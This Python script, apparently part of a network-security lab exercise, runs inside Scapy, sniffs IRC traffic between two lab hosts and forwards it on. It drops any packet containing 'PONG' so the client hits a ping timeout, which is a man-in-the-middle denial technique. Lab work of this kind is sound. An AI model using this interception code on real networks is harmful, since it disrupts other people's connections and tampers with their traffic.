# mod_pong.py - MOD3: bloquear PONG -> no se reenvia -> ping timeout.
#
# Se CARGA dentro de la consola de Scapy, despues de definir a mano:
#   >>> cli, srv = "172.20.0.20", "172.20.0.10"
#   >>> mc, ms = getmacbyip(cli), getmacbyip(srv)
#   >>> yo = get_if_hwaddr(conf.iface)
# y luego:
#   >>> exec(open("mod_pong.py").read())

def mod_pong(p):
    if not (p.haslayer(IP) and p.haslayer(TCP)) or p[Ether].src == yo:
        return
    dst = ms if p[IP].dst == srv else (mc if p[IP].dst == cli else None)
    if dst is None:
        return
    if p.haslayer(Raw) and b"PONG" in p[Raw].load:
        print("BLOQUEADO:", p[Raw].load)            # no se reenvia: se pierde
        return
    sendp(Ether(dst=dst) / p[IP], verbose=0)

print("[*] MOD3 bloqueo de PONG activa. Ctrl+C para detener.")
sniff(filter="tcp port 6667", prn=mod_pong, store=0)
